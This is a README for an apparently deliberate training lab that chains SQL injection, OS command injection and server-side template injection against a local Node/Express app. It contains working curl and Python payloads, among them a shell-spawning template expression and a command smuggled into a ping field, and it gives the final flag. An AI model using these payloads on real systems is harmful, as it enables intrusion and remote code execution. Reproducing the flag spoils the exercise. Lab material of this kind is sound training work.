# ReportVault — Boss App

**Category:** 06-injection
**Stack:** Node.js / Express / sql.js
**Port:** 14000

---

## Scenario

ReportVault is an internal reporting platform. Three injection
techniques from this category chain together — each stage unlocked by
a secret the previous one leaked:

```
Stage 1 (SQL injection, UNION-based)  → leak a staff API token
Stage 2 (OS command injection,        → leak a render key by reading
         gated behind the token)        a local file
Stage 3 (SSTI, gated behind BOTH       → full RCE reads the master
         secrets)                        flag file directly
```

## Quick Start

```bash
chmod +x run.sh
./run.sh   # port 14000
```

## Attack Chain

### Stage 1 — SQL Injection (UNION-based)

```bash
curl -s -G http://localhost:14000/api/reports/search \
  --data-urlencode "q=nonexistent%' UNION SELECT id, name, api_token FROM staff -- "
```

The returned row's `summary` field is the staff API token.

### Stage 2 — OS Command Injection (requires the Stage 1 token)

```bash
curl -s -X POST http://localhost:14000/api/diagnostics/ping \
  -H "X-Staff-Token: <token from stage 1>" \
  -H 'Content-Type: application/json' \
  -d '{"host":"localhost; cat render-key.txt"}'
```

The `stdout` field contains the render key.

### Stage 3 — Server-Side Template Injection (requires BOTH secrets)

```python
import json, urllib.request

cwd = "<absolute path to this boss app's directory>"
expr = ("process.binding('spawn_sync').spawn({"
        "file:'/bin/sh',args:['/bin/sh','-c','cat master-flag.txt'],"
        f"cwd:'{cwd}',"
        "stdio:[{type:'pipe',readable:true,writable:false},"
        "{type:'pipe',readable:false,writable:true},"
        "{type:'pipe',readable:false,writable:true}]"
        "}).output[1].toString()")
body = json.dumps({"template": "{{" + expr + "}}", "renderKey": "<key from stage 2>"}).encode()
req = urllib.request.Request("http://localhost:14000/api/reports/render", data=body,
                              headers={"Content-Type": "application/json",
                                       "X-Staff-Token": "<token from stage 1>"}, method="POST")
print(urllib.request.urlopen(req).read().decode())
```

**FINAL FLAG:** `RVB{sqli_leak_command_injection_leak_ssti_full_rce_chain}`

---

## Progress Check

```bash
curl -s http://localhost:14000/api/chain-status
```

## Chain Summary

```
[Stage 1]  SQL injection, raw string concatenation → staff API token leaked
    ↓
[Stage 2]  OS command injection, raw shell concatenation
           (gated behind the Stage 1 token) → render key leaked
    ↓
[Stage 3]  Server-side template injection, new Function() with zero
           sandboxing (gated behind BOTH secrets) → full RCE, master
           flag file read directly
```

Each stage is a technique straight out of this category's standalone
labs (Lab 1's UNION injection, Lab 4's raw shell concatenation, Lab 5's
unsandboxed template evaluation) — chained into the kind of real,
escalating compromise a single SQL injection finding can actually lead
to when internal tools trust whatever secret shows up in a request
header.
